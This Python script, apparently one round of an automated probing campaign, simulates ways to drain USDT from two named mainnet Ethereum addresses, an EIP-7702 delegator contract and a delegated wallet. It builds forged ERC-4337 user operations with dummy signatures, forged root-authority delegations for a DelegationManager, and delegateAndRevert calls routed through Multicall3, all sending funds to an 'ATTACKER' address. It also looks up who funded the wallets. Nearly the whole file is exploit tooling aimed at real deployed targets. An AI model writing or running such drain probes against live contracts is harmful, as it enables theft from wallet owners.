#!/usr/bin/env python3
"""Intent 140494 round 2: simulate permissionless drain paths for
0x63c0c19a (EIP7702StatelessDeleGator impl) and 0x43b18f8f (7702-delegated EOA):
  - EntryPoint v0.7 handleOps with crafted PackedUserOperation (sender=A / sender=B)
  - EntryPoint.delegateAndRevert (delegatecall context)
  - DelegationManager.redeemDelegations with forged Delegation (delegator=A / delegator=B)
  - ethplorer token-transfer history for A and B (who sent the 3123 USDT)
  - decode revert selectors
"""
import json, os, time, urllib.request, urllib.error, hashlib

OUT_DIR = "results-140494"
OUT_JSON = os.path.join(OUT_DIR, "probe6_140494b.json")
SUM_TXT = os.path.join(OUT_DIR, "summary-140494b.txt")
A = "0x63c0c19a282a1b52b07dd5a65b58948a07dae32b"
B = "0x43b18f8fb488e30d524757d78da1438881d1aaaa"
ATTACKER = "0x0000000000000000000000000000000000001111"
USDT = "0xdac17f958d2ee523a2206206994597c13d831ec7"
EP = "0x0000000071727de22e5e9d8baf0edac6f37da032"
DM = "0xdb9b1e94b5b69df7e401ddbede43491141047db3"
MC3 = "0xcA11bde05977b3631167028862bE2a173976CA11"
ROOT_AUTHORITY = "ff" * 32
RPC_HOSTS = [
    "https://ethereum.publicnode.com",
    "https://cloudflare-eth.com",
    "https://eth.drpc.org",
    "https://mainnet.gateway.tenderly.co",
    "https://eth-mainnet.public.blastapi.io",
]
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
sumlines = []
req_id = [0]

def log(s):
    print(s, flush=True); sumlines.append(s)

def http(url, data=None, timeout=45):
    h = {"User-Agent": UA, "Accept": "application/json,*/*"}
    if data is not None: h["Content-Type"] = "application/json"
    try:
        with urllib.request.urlopen(urllib.request.Request(url, data=data, headers=h), timeout=timeout) as r:
            raw = r.read().decode("utf-8", "replace")
            return {"http": r.status, "raw": raw}
    except urllib.error.HTTPError as e:
        try: raw = e.read().decode("utf-8", "replace")
        except Exception: raw = ""
        return {"http": e.code, "raw": raw[:200000]}
    except Exception as e:
        return {"error": repr(e)[:300]}

def keccak256(data: bytes) -> bytes:
    RC = [0x0000000000000001,0x0000000000008082,0x800000000000808A,0x8000000080008000,0x000000000000808B,0x0000000080000001,0x8000000080008081,0x8000000000008009,0x000000000000008A,0x0000000000000088,0x0000000080008009,0x000000008000000A,0x000000008000808B,0x800000000000008B,0x8000000000008089,0x8000000000008003,0x8000000000008002,0x8000000000000080,0x000000000000800A,0x800000008000000A,0x8000000080008081,0x8000000000008080,0x0000000080000001,0x8000000080008008]
    ROT = [[0,36,3,41,18],[1,44,10,45,2],[62,6,43,15,61],[28,55,25,21,56],[27,20,39,8,14]]
    M = (1 << 64) - 1
    def rol(x, n): return ((x << n) | (x >> (64 - n))) & M
    rate = 136
    data = bytearray(data) + b"\x01"
    while len(data) % rate != 0: data.append(0)
    data[-1] |= 0x80
    st = [[0] * 5 for _ in range(5)]
    for off in range(0, len(data), rate):
        block = data[off:off + rate]
        for i in range(rate // 8):
            x, y = i % 5, i // 5
            st[x][y] ^= int.from_bytes(block[i*8:(i+1)*8], "little")
        for rnd in range(24):
            C = [st[x][0] ^ st[x][1] ^ st[x][2] ^ st[x][3] ^ st[x][4] for x in range(5)]
            D = [C[(x - 1) % 5] ^ rol(C[(x + 1) % 5], 1) for x in range(5)]
            for x in range(5):
                for y in range(5): st[x][y] ^= D[x]
            B = [[0] * 5 for _ in range(5)]
            for x in range(5):
                for y in range(5): B[y][(2 * x + 3 * y) % 5] = rol(st[x][y], ROT[x][y])
            for x in range(5):
                for y in range(5): st[x][y] = B[x][y] ^ ((~B[(x + 1) % 5][y]) & B[(x + 2) % 5][y])
            st[0][0] ^= RC[rnd]
    outb = bytearray()
    for i in range(4):
        outb += st[i % 5][i // 5].to_bytes(8, "little")
    return bytes(outb[:32])

def sel(sig): return bytes(keccak256(sig.encode())[:4]).hex()
def wb(x): return int(x).to_bytes(32, "big")
def enc_bytes(b):
    if isinstance(b, str): b = bytes.fromhex(b[2:]) if b.startswith("0x") else b.encode()
    return wb(len(b)) + b + b"\x00" * ((32 - len(b) % 32) % 32)
def padlen(n): return (n + 31) // 32 * 32

def rpc(method, params):
    for h in RPC_HOSTS:
        req_id[0] += 1
        body = json.dumps({"jsonrpc": "2.0", "id": req_id[0], "method": method, "params": params}).encode()
        r = http(h, data=body, timeout=25)
        if "raw" in r and r.get("raw", "").lstrip().startswith("{"):
            try:
                j = json.loads(r["raw"])
                if "result" in j: return {"host": h, "result": j["result"], "error": None}
                return {"host": h, "result": None, "error": j.get("error")}
            except Exception:
                pass
    return {"host": None, "result": None, "error": r}

def call(to, data, frm):
    return rpc("eth_call", [{"to": to, "data": data, "from": frm}, "latest"])

def enc_bytes_array(items):
    n = len(items); base = 32 * n
    offs = []; tails = b""; cur = base
    for it in items:
        offs.append(cur); t = enc_bytes(it); tails += t; cur += len(t)
    return wb(n) + b"".join(wb(o) for o in offs) + tails

def addr(a): return int(a, 16)

def enc_puo(sender, nonce, init_code, call_data, vgl, cgl, max_fee, prio_fee, pm_data, sig):
    agl = (vgl << 128) | cgl
    gf = (prio_fee << 128) | max_fee
    o2 = 288
    o3 = o2 + 32 + padlen(len(init_code))
    o7 = o3 + 32 + padlen(len(call_data))
    o8 = o7 + 32 + padlen(len(pm_data))
    head = wb(addr(sender)) + wb(nonce) + wb(o2) + wb(o3) + wb(agl) + wb(50000) + wb(gf) + wb(o7) + wb(o8)
    return head + enc_bytes(init_code) + enc_bytes(call_data) + enc_bytes(pm_data) + enc_bytes(sig)

def handleops_calldata(puo, beneficiary):
    # ops array of 1 dynamic element
    arr = wb(1) + wb(0x20) + puo
    return bytes.fromhex(sel("handleOps((address,uint256,bytes,bytes,bytes32,uint256,bytes32,bytes,bytes)[],address)")) + wb(0x40) + wb(addr(beneficiary)) + arr

def enc_exec_struct(target, value, cd):
    return (bytes.fromhex(sel("execute((address,uint256,bytes))")) + wb(0x20) + wb(addr(target)) + wb(value) + wb(0x60) + enc_bytes(cd))

def enc_exec_mode(target, value, cd):
    packed = bytes.fromhex(target[2:]) + int(value).to_bytes(32, "big") + cd
    return bytes.fromhex(sel("execute(bytes32,bytes)")) + b"\x00" * 32 + wb(0x40) + enc_bytes(packed)

def enc_caveat(enforcer, terms, args):
    o_terms = 96
    o_args = o_terms + 32 + padlen(len(terms))
    return wb(addr(enforcer)) + wb(o_terms) + wb(o_args) + enc_bytes(terms) + enc_bytes(args)

def enc_delegation(delegate, delegator, authority_hex, caveats_enc_list, salt, signature):
    # caveats_enc_list: list of already-encoded Caveat tuples
    if caveats_enc_list:
        base = 32 * len(caveats_enc_list)
        offs = []; tails = b""; cur = base
        for c in caveats_enc_list:
            offs.append(cur); tails += c; cur += len(c)
        cav = wb(len(caveats_enc_list)) + b"".join(wb(o) for o in offs) + tails
    else:
        cav = wb(0)
    head = 6 * 32
    o_cav = head
    o_sig = head + len(cav)
    return (wb(addr(delegate)) + wb(addr(delegator)) + bytes.fromhex(authority_hex) + wb(o_cav)
            + wb(salt) + wb(o_sig) + cav + enc_bytes(signature))

def enc_delegation_array(delegs):
    if not delegs: return wb(0)
    base = 32 * len(delegs)
    offs = []; tails = b""; cur = base
    for d in delegs:
        offs.append(cur); tails += d; cur += len(d)
    return wb(len(delegs)) + b"".join(wb(o) for o in offs) + tails

def redeem_calldata(perm_ctx_bytes_list, modes_list, exec_data_list):
    # modes_list: list of bytes32 hex strings; exec_data_list: list of bytes
    p1 = enc_bytes_array(perm_ctx_bytes_list)
    modes_bytes = b"".join(bytes.fromhex(m[2:]) if m.startswith("0x") else bytes.fromhex(m) for m in modes_list)
    p2 = wb(len(modes_list)) + modes_bytes
    p3 = enc_bytes_array(exec_data_list)
    head = 96
    o1 = head; o2 = o1 + len(p1); o3 = o2 + len(p2)
    return (bytes.fromhex(sel("redeemDelegations(bytes[],bytes32[],bytes[])")) + wb(o1) + wb(o2) + wb(o3)
            + p1 + p2 + p3)

def mc3_aggregate3(target, call_data_bytes):
    # aggregate3(Call3[]) where Call3 = (address target, bool allowFailure, bytes callData)
    # single dynamic array param -> offset 0x20; array: len 1; elem offset (rel to after len) = 0x20; tuple...
    caveat_enc = wb(0x60); # header fields: target, allowFailure, offset
    tup = wb(addr(target)) + wb(1) + wb(0x60) + enc_bytes(call_data_bytes)
    arr = wb(1) + wb(0x20) + tup
    return bytes.fromhex(sel("aggregate3((address,bool,bytes)[])")) + wb(0x20) + arr

def main():
    os.makedirs(OUT_DIR, exist_ok=True)
    out = {"intent": 140494, "round": 2, "generated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    out["selectors"] = {
        "NotEntryPointOrSelf()": sel("NotEntryPointOrSelf()"),
        "NotEntryPoint()": sel("NotEntryPoint()"),
        "UnauthorizedCallContext()": sel("UnauthorizedCallContext()"),
        "NotSelf()": sel("NotSelf()"),
        "ECDSAInvalidSignature()": sel("ECDSAInvalidSignature()"),
        "FailedOpWithRevert(uint256,string,bytes)": sel("FailedOpWithRevert(uint256,string,bytes)"),
        "handleOps": sel("handleOps((address,uint256,bytes,bytes,bytes32,uint256,bytes32,bytes,bytes)[],address)"),
        "delegateAndRevert": sel("delegateAndRevert(address,bytes)"),
        "redeemDelegations": sel("redeemDelegations(bytes[],bytes32[],bytes[])"),
        "aggregate3": sel("aggregate3((address,bool,bytes)[])"),
    }
    log("SELECTORS " + json.dumps(out["selectors"]))

    transfer_cd = bytes.fromhex(sel("transfer(address,uint256)")) + wb(addr(ATTACKER)) + wb(1000000)
    exec_struct = enc_exec_struct(USDT, 0, transfer_cd)

    sims = {}
    def sim(name, to, data, frm):
        rr = call(to, data, frm)
        sims[name] = {"to": to, "from": frm, "data_len": len(data), "result": rr.get("result"), "error": rr.get("error")}
        log("SIM %s to=%s -> result=%s err=%s" % (name, to, (rr.get("result") or "")[:200], json.dumps(rr.get("error"))[:500]))
        time.sleep(0.12)

    # 1) handleOps with crafted userOp, sender=A and sender=B
    for lab, sender in (("A", A), ("B", B)):
        puo = enc_puo(sender, 0, b"", enc_exec_struct(USDT, 0, transfer_cd), 300000, 300000, 2 * 10**9, 1 * 10**9, b"", b"\x00" * 65)
        cd = handleops_calldata(puo, ATTACKER)
        sim("handleOps_sender_%s" % lab, EP, "0x" + cd.hex(), ATTACKER)
        # handleOps with zero signature but also with a 65-byte 'max' sig, same result expected

    # 2) delegateAndRevert direct on A and B (delegatecall context in EntryPoint)
    for lab, tgt in (("A", A), ("B", B)):
        data = bytes.fromhex(sel("delegateAndRevert(address,bytes)")) + wb(addr(tgt)) + wb(0x40) + enc_bytes(exec_struct)
        sim("delegateAndRevert_%s_exec" % lab, EP, "0x" + data.hex(), ATTACKER)

    # 3) delegateAndRevert via Multicall3.aggregate3 calling A.execute
    agg = mc3_aggregate3(A, exec_struct)
    data = bytes.fromhex(sel("delegateAndRevert(address,bytes)")) + wb(addr(MC3)) + wb(0x40) + enc_bytes(agg)
    sim("delegateAndRevert_multicall3_to_A_exec", EP, "0x" + data.hex(), ATTACKER)

    # 4) DelegationManager.redeemDelegations forged delegation (delegator=A / delegator=B)
    for lab, delg in (("A", A), ("B", B)):
        d = enc_delegation(ATTACKER, delg, ROOT_AUTHORITY, [], 0, b"\x00" * 65)
        perm = enc_delegation_array([d])
        rc = redeem_calldata([perm], ["0x" + "00" * 32], [bytes.fromhex(A[2:]) + (0).to_bytes(32, "big") + transfer_cd])
        sim("redeemDelegations_delegator_%s" % lab, DM, "0x" + rc.hex(), ATTACKER)

    # 4b) self-authorized empty delegation -> DelegationManager calls msg.sender.executeFromExecutor
    perm0 = enc_delegation_array([])
    rc0 = redeem_calldata([perm0], ["0x" + "00" * 32], [bytes.fromhex(A[2:]) + (0).to_bytes(32, "big") + transfer_cd])
    sim("redeemDelegations_empty_selfauth", DM, "0x" + rc0.hex(), ATTACKER)

    # 5) ethplorer history (who sent the USDT to A)
    for lab, a in (("A", A), ("B", B)):
        for ep in ("getAddressTokenTransfers", "getAddressTransactions"):
            r = http("https://api.ethplorer.io/%s/%s?apiKey=freekey&limit=100" % (ep, a), timeout=30)
            out.setdefault("ethplorer", {}).setdefault(lab, {})[ep] = r
            log("ETHPLORER %s %s http=%s len=%s head=%s" % (lab, ep, r.get("http"), len(r.get("raw", "")), (r.get("raw") or "")[:300].replace("\n", " ")))
            time.sleep(1.2)

    out["sims"] = sims
    out["generated_at_end"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(OUT_JSON, "w") as f: json.dump(out, f)
    with open(SUM_TXT, "w") as f: f.write("\n".join(sumlines) + "\n")
    log("DONE")

if __name__ == "__main__":
    main()
